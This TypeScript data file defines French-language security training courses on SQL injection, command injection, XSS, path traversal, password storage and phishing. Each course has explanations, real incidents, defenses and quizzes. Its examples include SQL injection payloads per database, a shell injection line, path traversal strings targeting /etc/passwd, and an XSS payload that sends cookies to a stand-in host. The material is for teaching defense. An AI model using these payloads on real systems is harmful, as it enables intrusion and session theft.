import { moreCourses } from './courses-more';

export type CourseSection = {
  title: string;
  body: string[];
  code?: string;
};

export type QuizQuestion = {
  question: string;
  options: string[];
  answer: number;
  explanation: string;
};

export type Course = {
  id: string;
  title: string;
  emoji: string;
  level: 'Débutant' | 'Intermédiaire' | 'Avancé';
  duration: string;
  summary: string;
  sections: CourseSection[];
  realCase: { title: string; year: string; impact: string; facts: string[] };
  defenses: string[];
  quiz: QuizQuestion[];
  exerciseId?: string;
};

export const courses: Course[] = [
  {
    id: 'injection-sql',
    title: 'Injection SQL',
    emoji: '🏦',
    level: 'Intermédiaire',
    duration: '10 min',
    summary:
      'La faille la plus rentable du web : faire parler la base de données à travers un champ de formulaire.',
    sections: [
      {
        title: '1. Le mécanisme',
        body: [
          "Quand une application construit sa requête en collant directement la saisie utilisateur dans une chaîne SQL, l'attaquant peut fermer la chaîne avec une apostrophe et y injecter sa propre logique.",
          "Une « tautologie » comme OR '1'='1' rend une condition toujours vraie : le serveur croit que le mot de passe est correct.",
        ],
        code: "SELECT * FROM users WHERE username='admin' AND password='' OR '1'='1' --'",
      },
      {
        title: '2. Enchaîner les étapes (chaîne réaliste)',
        body: [
          "1. Compter les colonnes : ORDER BY n (montez jusqu'à l'erreur), ou sonder avec UNION SELECT null, null, null (une ligne de NULL en retour confirme 3 colonnes).",
          "2. Énumérer les tables via le catalogue du SGBD (information_schema sous MySQL/PG, sqlite_master sous SQLite, all_tables sous Oracle, sys.tables sous SQL Server).",
          "3. Extraire : UNION SELECT username, email, password FROM customers --",
          "L'erreur SQL affichée à l'écran (« Unknown column '4' in 'order clause' ») est une mine d'information : on ne doit jamais montrer l'erreur brute.",
        ],
        code: "SELECT username, email, password FROM customers WHERE username='' union select null, table_name, null FROM information_schema.tables -- '",
      },
      {
        title: '3. Adapter selon le SGBD',
        body: [
          "MySQL : commentaire--, #, UNION, catalogue information_schema (table_schema=database()). Concaténation CONCAT.",
          "PostgreSQL : -- et /* */, information_schema (table_schema='public'), ::text pour typer, concaténation ||.",
          "Oracle : -- et /* */, aucun #, catalogue all_tables/user_tables, un SELECT sans table exige FROM dual, concaténation ||.",
          "SQL Server : -- et /* */, catalogue sys.tables (ou information_schema), empilement de requêtes possible avec ;, concaténation +.",
          "SQLite : -- et /* */, catalogue sqlite_master, pas d'utilisateur/de base multiples.",
        ],
        code: "MySQL  : ' union select null, table_name, null from information_schema.tables where table_schema=database() --\nPG     : ' union select null, table_name, null from information_schema.tables where table_schema='public' --\nOracle : ' union select null, table_name, null from all_tables where rownum <= 5 --\nMSSQL  : ' union select null, name, null from sys.tables --\nSQLite : ' union select null, name, null from sqlite_master where type='table' --",
      },
      {
        title: '4. Automatisation',
        body: [
          "Des outils comme sqlmap automatisent toute la chaîne : détection, contournement de filtres (WAF), extraction. Une seule page vulnérable suffit.",
        ],
      },
    ],
    realCase: {
      title: 'TalkTalk — piratage du FAI britannique',
      year: '2015',
      impact: '157 000 clients : noms, dates de naissance, adresses, comptes bancaires',
      facts: [
        "L'attaque a exploité une injection SQL sur une page web héritée d'un ancien système (Tiscali), jamais mise à jour.",
        "Deux adolescents de 15-16 ans ont été inculpés — l'attaque était d'une simplicité déconcertante.",
        "Amende record de 400 000 £ infligée par l'ICO pour négligence en protection des données.",
        "Autre précédent : Heartland Payment (2008), injection SQL sur une application web interne, ~130 millions de cartes bancaires compromises.",
      ],
    },
    defenses: [
      'Requêtes préparées (paramètres bindés) SYSTEMATIQUEMENT — plus aucun collage de chaînes',
      'Séparer les comptes de base de données en lecture / écriture, principe du moindre privilège',
      'Ne jamais afficher les erreurs SQL brutes à l\'utilisateur (et les logger côté serveur)',
      'WAF + détection d\' anomalies : défense en profondeur, jamais la seule barrière',
    ],
    quiz: [
      {
        question: "Quelle entrée contourne le plus souvent une authentification vulnérable ?",
        options: [
          "admin / admin123",
          "' OR '1'='1' --",
          "<script>alert(1)</script>",
          "../../etc/passwd",
        ],
        answer: 1,
        explanation: "La tautologie rend la condition WHERE toujours vraie, le commentaire neutralise le reste de la requête.",
      },
      {
        question: "Quelle contre-mesure élimine la faille à la racine ?",
        options: [
          "Un WAF en amont",
          "Encoder les apostrophes dans les logs",
          "Des requêtes préparées avec paramètres liés",
          "Masquer le formulaire avec JavaScript",
        ],
        answer: 2,
        explanation: "Le WAF et le JS sont des contournements devinables. La requête préparée sépare structure et données : l'injection devient impossible.",
      },
    ],
    exerciseId: 'ex-sqli',
  },
  {
    id: 'injection-commandes',
    title: "Injection de commandes",
    emoji: '📡',
    level: 'Débutant',
    duration: '8 min',
    summary:
      "Quand un paramètre est transmis au shell d'un serveur, un simple séparateur transforme l'utilisateur en administrateur.",
    sections: [
      {
        title: '1. Le mécanisme',
        body: [
          "Beaucoup de fonctionnalités interrogent le système : ping, conversion d'image, compression, sauvegarde. Le code assemble une chaîne et l'envoie au shell.",
          "Les méta-caractères du shell (; && | ` $( )) permettent d'ajouter une commande après celle prévue par le programmeur.",
        ],
        code: 'sh -c "ping -c 2 8.8.8.8; whoami"',
      },
      {
        title: '2. Ce que l\'attaquant voit',
        body: [
          "Le retard anormal d'une réponse (« ping s'arrête 3 secondes de plus ») révèle souvent une exécution aveugle : la commande s'exécute, la sortie n'est pas affichée.",
          "Des canaux masqués (DNS, HTTP sortant, délai) permettent alors d'exfiltrer les données sans feedback visuel.",
        ],
      },
      {
        title: '3. Changement d\'échelle',
        body: [
          "Injectée dans un outil massivement déployé, cette classe de faille devient une vague mondiale : la compromission se fait en masse, en quelques heures, sans interaction humaine.",
        ],
      },
    ],
    realCase: {
      title: 'Shellshock — la faille de Bash',
      year: '2014',
      impact: 'Des centaines de milliers de serveurs web, CGIs, NFS exposés en quelques heures',
      facts: [
        "CVE-2014-6271 : Bash exécute du code glissé dans des variables d'environnement mal analysées.",
        "Les bots ont balayé tout l'Internet public en moins de 24h, cherchant des CGIs vulnérables.",
        "Utilisée notamment pour installer des botnets et transformer des serveurs en relais d'attaques.",
        "Le même réflexe d'assemblement de chaînes shell est aujourd'hui exploité via les pipelines CI/CD mal protégés.",
      ],
    },
    defenses: [
      'Ne PAS invoquer le shell : utiliser les API natives du langage (librairie ping, Pillow, etc.)',
      'Si inévitable : liste blanche de valeurs autorisées (IP, codes pays), jamais blacklist de caractères',
      'Échapper les arguments avec des mécanismes dédiés (shlex.quote, escapeshellarg)',
      'Compte de service à moindre privilège + séparation réseau (la compromission web ne doit pas donner accès au reste)',
    ],
    quiz: [
      {
        question: "Quel caractère n'est PAS un séparateur de commande shell ?",
        options: [';', '$(', '&&', '@'],
        answer: 3,
        explanation: "@ n'a aucune signification spéciale pour bash ; les trois autres permettent d'enchaîner ou substituer des commandes.",
      },
      {
        question: "La bonne défense structurelle ?",
        options: [
          "Filtrer les points-virgules côté client",
          "Appeler directement l'API système au lieu d'un shell",
          "Chiffrer les paramètres",
          "Bloquer les requêtes POST",
        ],
        answer: 1,
        explanation: "Sans shell, plus de méta-caractères : la classe de faille disparaît. Le filtrage de caractères est toujours contournable.",
      },
    ],
    exerciseId: 'ex-cmdi',
  },
  {
    id: 'xss',
    title: 'Cross-Site Scripting (XSS)',
    emoji: '💉',
    level: 'Débutant',
    duration: '9 min',
    summary:
      "Faire exécuter du JavaScript dans le navigateur des autres utilisateurs : du piratage à l'échelle humaine.",
    sections: [
      {
        title: '1. Trois familles',
        body: [
          "Réfléchie : le payload arrive dans la requête (paramètre d'URL, champ de recherche) et ressort dans la réponse.",
          "Stockée : le payload est enregistré (commentaire, profil) et exécuté chez chaque visiteur. La plus destructrice.",
          "DOM : le JavaScript client convoque la donnée non filtrée (location.hash, innerHTML).",
        ],
        code: "<img src=x onerror=\"fetch('https://vol.example/steal?c='+document.cookie)\">",
      },
      {
        title: '2. Le vol de session',
        body: [
          "document.cookie contient souvent le jeton de session (s'il n'est pas HttpOnly) : une victime connectée peut être « clonée » sans jamais connaître son mot de passe.",
          "Un simple lien envoyé par email suffit pour la version réfléchie — c'est la combinaison phishing + XSS qui rend la faille redoutable.",
        ],
      },
      {
        title: '3. Changement d\'échelle',
        body: [
          "Injectée dans un outil massivement déployé, cette classe de faille devient un ver (worm) capable de s'auto-propager : chaque victime devient le vecteur suivant.",
        ],
      },
    ],
    realCase: {
      title: 'Samy — le ver MySpace',
      year: '2005',
      impact: '1 million de profils infectés en moins de 20 heures',
      facts: [
        "Samy Kamkar a profité d'une XSS stockée : MySpace filtrait <script> mais pas d'autres balises ni attributs d'événements.",
        "Chaque visiteur d'un profil infecté exécutait le ver, qui s'ajoutait l'auteur en « héros » et se recopiait sur son profil.",
        "MySpace a été forcé de couper le site 20 heures ; Samy a écopé de 3 ans de probation et d'un interdit d'accès à Internet sans supervision.",
        "Cousin moderne : les skimmers Magecart (British Airways, 2018 — 380 000 cartes volées) injectés dans des pages de paiement.",
      ],
    },
    defenses: [
      'Encoder la sortie selon le contexte HTML (texte, attribut, URL, JS) — des librairies dédiées comme DOMPurify côté client',
      'Content-Security-Policy stricte (pas de script inline non signé) pour limiter la portée',
      'Cookies HttpOnly, Secure, SameSite : même avec XSS, le cookie reste inaccessible à JS',
      'Header X-Content-Type-Options + ne jamais refléter du HTML brut dans les paramètres',
    ],
    quiz: [
      {
        question: 'Quelle XSS est la plus dangereuse ?',
        options: [
          'Réfléchie, avec payload dans URL',
          'Stockée : enregistrée côté serveur',
          'DOM, sans interaction serveur',
          'Toutes équivalentes',
        ],
        answer: 1,
        explanation: "La XSS stockée se déclenche pour tous les visiteurs du contenu infecté, en continu, sans clic sur un lien crafté.",
      },
      {
        question: 'Un cookie HttpOnly protège contre…',
        options: [
          'Le vol du cookie par JavaScript',
          'Toutes les XSS',
          'Le clickjacking',
          'Le CSRF',
        ],
        answer: 0,
        explanation: "JS ne peut plus lire le cookie, mais la XSS reste capable d'agir pour la victime (actions, csrf interne, keylogger DOM).",
      },
    ],
    exerciseId: 'ex-xss',
  },
  {
    id: 'traversee-chemins',
    title: 'Traversée de répertoires',
    emoji: '📂',
    level: 'Intermédiaire',
    duration: '8 min',
    summary:
      "Sortir du dossier autorisé avec ../ pour lire n'importe quel fichier du serveur.",
    sections: [
      {
        title: '1. Le mécanisme',
        body: [
          "Un serveur télécharge un fichier demandé : /var/www/docs/rapport.pdf. L'utilisateur fournit le nom de fichier… qui est concaténé au chemin de base.",
          "Un ../ remonte d'un dossier : ../../etc/passwd devient lisible. Un chemin absolu (/etc/passwd) court-circuite carrément la base.",
          "Sur Windows : ..\\..\\windows\\win.ini",
        ],
        code: 'GET /download?file=../../etc/passwd',
      },
      {
        title: '2. Contourner les filtres',
        body: [
          "Les filtres naïfs suppriment une fois la chaîne '../' : ....//  redevient ../ après nettoyage.",
          "Encodage URL : %2e%2e%2f — certains serveurs décodent une seconde fois (double encoding, cf. Apache CVE-2021-41773/42013).",
          "Antislash, chemins null-byte (historique PHP), longueur excessive : la créativité de l'attaquant est la seule limite.",
        ],
      },
      {
        title: '3. Changement d\'échelle',
        body: [
          "Injectée dans un outil massivement déployé, cette classe de faille prend une ampleur mondiale : tous les serveurs à jour du logiciel vulnérable sont touchés en même temps.",
        ],
      },
    ],
    realCase: {
      title: 'Apache Path Traversal → RCE',
      year: '2021',
      impact: 'Des milliers de serveurs exposés en octobre 2021 (CVE-2021-41773 puis 42013)',
      facts: [
        "Un décodage d'URL redondant laissait passer %2e%2e%2f au-delà du Document Root sur Apache 2.4.49/2.4.50.",
        "Sur des configurations avec mod_cgi, la traversée donnait directement l'exécution de code à distance (RCE).",
        "Exploitée en masse par des bots quelques jours après la publication du patch : la vulnérabilité parcourait l'Internet mondial en une semaine.",
        "Fiche de référence : alerte CERT-FR du 11 octobre 2021, exploitation massive constatée.",
      ],
    },
    defenses: [
      'Ne PAS construire de chemin à partir de la saisie : identifiant → nom de fichier mappé côté serveur',
      'Si inévitable : canonicaliser le chemin (realpath) puis vérifier qu\'il est bien DANS le dossier autorisé (strncmp)',
      "Refuser les caractères de traversée ET les encodages avant toute logique",
      'Serveur applicatif avec chroot / conteneur à permissions minimales',
    ],
    quiz: [
      {
        question: 'Que fait un filtre qui retire UNE fois "../" du payload "....//....//" ?',
        options: [
          'Il bloque la traversée',
          'Il la laisse passer',
          'Il encode la chaîne restante',
          'Il plante le serveur',
        ],
        answer: 1,
        explanation: "Après retrait d'un '../' central, ....// devient ../ — le filtre crée lui-même la faille qu'il voulait fermer.",
      },
      {
        question: 'Le bon contrôle côté serveur ?',
        options: [
          'Blacklister "etc/passwd"',
          'Comparer le chemin canonicalisé au préfixe autorisé',
          'Bloquer les URL contenant des points',
          'Limiter la longueur du paramètre',
        ],
        answer: 1,
        explanation: "On normalise le chemin puis on vérifie qu'il démarre bien par la racine autorisée : la vérification est structurelle, pas un filtrage de motifs.",
      },
    ],
    exerciseId: 'ex-path',
  },
  {
    id: 'mots-de-passe',
    title: 'Mots de passe & fuites de données',
    emoji: '🔑',
    level: 'Débutant',
    duration: '10 min',
    summary:
      "Pourquoi « Azerty2023! » est cassable en minutes, et pourquoi une passphrase longue gagne — avec les vrais chiffres.",
    sections: [
      {
        title: '1. Le stockage',
        body: [
          "Un mot de passe ne doit JAMAIS être stocké en clair ni en SHA-256 simple. Le bon outil : un hash lent et salé (bcrypt, argon2id).",
          "Sans sel, deux utilisateurs au même mot de passe auront le même hash — et le dictionnaire s'applique à toute la base d'un coup.",
          "En clair : lorsque la base fuit, c'est la catastrophe totale (cf. MyFitnessPal, 2018 : 124 millions de comptes, hachés SHA-1 sans sel).",
        ],
        code: '# BAD: sha256(password)\n# GOOD: argon2id(password, salt Rainbow, m=64MB, t=3)',
      },
      {
        title: '2. Le cracking',
        body: [
          "Hashcat ou John the Ripper testent des milliards de combinaisons par seconde sur GPU. Un SHA-256 simple tombe presque toujours.",
          "Les dictionnaires s'adaptent aux échecs de politique : P@ssw0rd!, Azerty123, Nom Entreprise2024! — les « règles de complexité » produisent des mots de passe prévisibles.",
          "Réutilisation inter-sites : une fuite de forum mineur donne les identifiants d'un compte professionnel (credential stuffing).",
        ],
      },
      {
        title: '3. Le secret de la solidité',
        body: [
          "La longueur prime sur la complexité : une passphrase de 4 mots aléatoires est à la fois mémorisable et hors de portée des dictionnaires.",
          "La recommandation NIST SP 800-63B : longueur ≥ 12-15 caractères, vérification contre les fuites connues, PAS de rotation forcée ni de règles de complexité magiques.",
        ],
      },
    ],
    realCase: {
      title: 'LinkedIn — la fuite qui a tout changé',
      year: '2012',
      impact: '6,5 millions de hashes SHA-1 non salés publiés, 117 millions décodées par la suite',
      facts: [
        "LinkedIn avait haché ses mots de passe en SHA-1 SANS SEL : 90 % des mots de passe ont été retrouvés en quelques jours de calcul.",
        "Conséquence en cascade : les identifiants réutilisés ont servi à compromettre des comptes email, cloud, réseaux pro d'autres utilisateurs.",
        "Dans le même registre : la collection rockyou.txt (14 millions de mots de passe réels) reste le dictionnaire de base de tout attaquant.",
        "Leçon : un hash « faible » fuité = des millions de comptes secondaires compromis par simple réutilisation.",
      ],
    },
    defenses: [
      'argon2id ou bcrypt avec sel unique par utilisateur, coût calibré (~100-300ms)',
      'Protéger l\'accélération : les hashs lents coûtent aussi au serveur (protection anti brute-force intégrée)',
      'Vérifier les nouveaux mots de passe contre les fuites connues (API Have I Been Pwned, k-anonymity)',
      'MFA obligatoire sur les comptes sensibles : le mot de passe n\'est plus le seul facteur',
      'Gestionnaires de mots de passe encouragés : longues passphrases uniques, impossibles à mémoriser partout',
    ],
    quiz: [
      {
        question: "Quel stockage de mot de passe est correct ?",
        options: [
          'SHA-256 de la concaténation user+password',
          'MD5 avec un sel global',
          'argon2id avec un sel unique et coût élevé',
          'AES avec une clé dans le code',
        ],
        answer: 2,
        explanation: "argon2id est conçu pour être lent, avec sel individuel. AES est chiffrement (réversible), pas hachage.",
      },
      {
        question: 'Le facteur qui rend un mot de passe réellement difficile à cracker ?',
        options: [
          'Beaucoup de caractères spéciaux',
          'Remplacer des lettres par des chiffres',
          'Une grande longueur + absence dans les dictionnaires',
          'Un changement tous les 30 jours',
        ],
        answer: 2,
        explanation: "Les GPU testent tous les « variantes de complexité » en premier. La longueur et l'imprévisibilité (passphrase) multiplient exponentiellement l'espace de recherche.",
      },
    ],
    exerciseId: 'ex-hash',
  },
  {
    id: 'phishing',
    title: 'Phishing & ingénierie sociale',
    emoji: '🎣',
    level: 'Débutant',
    duration: '8 min',
    summary:
      "L'humain est le premier point d'entrée de 8 attaques sur 10. Apprenez à repérer les signaux.",
    sections: [
      {
        title: '1. Les leviers psychologiques',
        body: [
          "Urgence (« sous 24h »), autorité (« la direction »), peur (« votre compte sera débité ») : le messager court-circuite la réflexion.",
          "La brèche s'améliore : les fautes d'orthographe quasi disparues grâce aux LLM. Le domaine de l'expéditeur et le lien réel restent les indices fiables.",
        ],
      },
      {
        title: '2. Où cliquer : lire un lien',
        body: [
          "Le texte visible ne fait PAS foi : survolez (desktop) ou appuyez longuement (mobile).",
          "lisez le domaine de DROITE à GAUCHE : dans secure.laposte.com.vérif-pxy.info, le vrai propriétaire est vérif-pxy.info. Tout ce qui suit le TLD n'est qu'un habillage.",
          "Une double extension (.fr.com), des tirets rapprochants un domaine connu (banque-securite.com) sont suspects.",
        ],
      },
      {
        title: '3. Le chaînon humain',
        body: [
          "Spear phishing, fraude au président, fausse demande de virement : la cible est précise, le scénario habillé avec des vraies informations (LinkedIn, site de l'entreprise).",
          "La parade organisationnelle : un canal de vérification (rappel téléphonique sur un annuaire connu) pour toute action financière ou d'accès.",
        ],
      },
    ],
    realCase: {
      title: "Le smishing aux colis : l'arnaque de masse française",
      year: 'depuis 2020',
      impact: 'Des millions de SMS frauduleux imitant La Poste, Chronopost, DPD',
      facts: [
        "Le motif « colis bloqué, 1,99 € à régler » a rapporté des millions d'euros : l'escroc encaisse à petite échelle les identifiants de cartes bancaires sur des milliers de victimes.",
        "En 2022-2023, plusieurs réseaux ont été démantelés en France ; les fake-SMS circulaient via des plateformes d'envoi de masse louées à l'étranger.",
        "Cousin professionnel : la fraude au bilan du président (magecart inclus) coûte en moyenne aux PME françaises plusieurs dizaines de milliers d'euros par incident.",
      ],
    },
    defenses: [
      'Vérifier le domaine réel du lien (droite → gauche) et l\'expéditeur en entier, jamais le nom affiché',
      'Ne jamais valider une action sensible par le canal demandé : rappeler via un numéro officiel connu',
      'MFA et passkeys : même identifiants volés, le compte reste protégé',
      'Signaler (signal-spam, 33700) et faire monter l\'alerte interne — le collègue suivant est protégé',
    ],
    quiz: [
      {
        question: 'Dans "secure.banque-xyz.com.login-verif.net", qui possède le domaine ?',
        options: ['banque-xyz.com', 'login-verif.net', 'secure.banque-xyz', 'com.login-verif'],
        answer: 1,
        explanation: "On lit de droite à gauche : le TLD est .net, le proprio est login-verif.net. Tout le reste est un sous-domaine déguisé.",
      },
      {
        question: 'Le bon réflexe face à une demande de virement « du PDG » ?',
        options: [
          'Répondre à l\'email pour confirmer',
          'Appeler le PDG sur le numéro connu en interne, puis valider par un circuit documenté',
          'Transférer au service comptabilité sans vérifier',
          'Attendre 24h puis payer si rien ne bouge',
        ],
        answer: 1,
        explanation: "La fraude au président se déjoue par un canal de contre-vérification (rappel sur l'annuaire interne connu) + une procédure de double validation écrite.",
      },
    ],
    exerciseId: 'ex-phishing',
  },
];

export const allCourses: Course[] = [...courses, ...moreCourses];

export function getCourse(id: string): Course | undefined {
  return allCourses.find((c) => c.id === id);
}
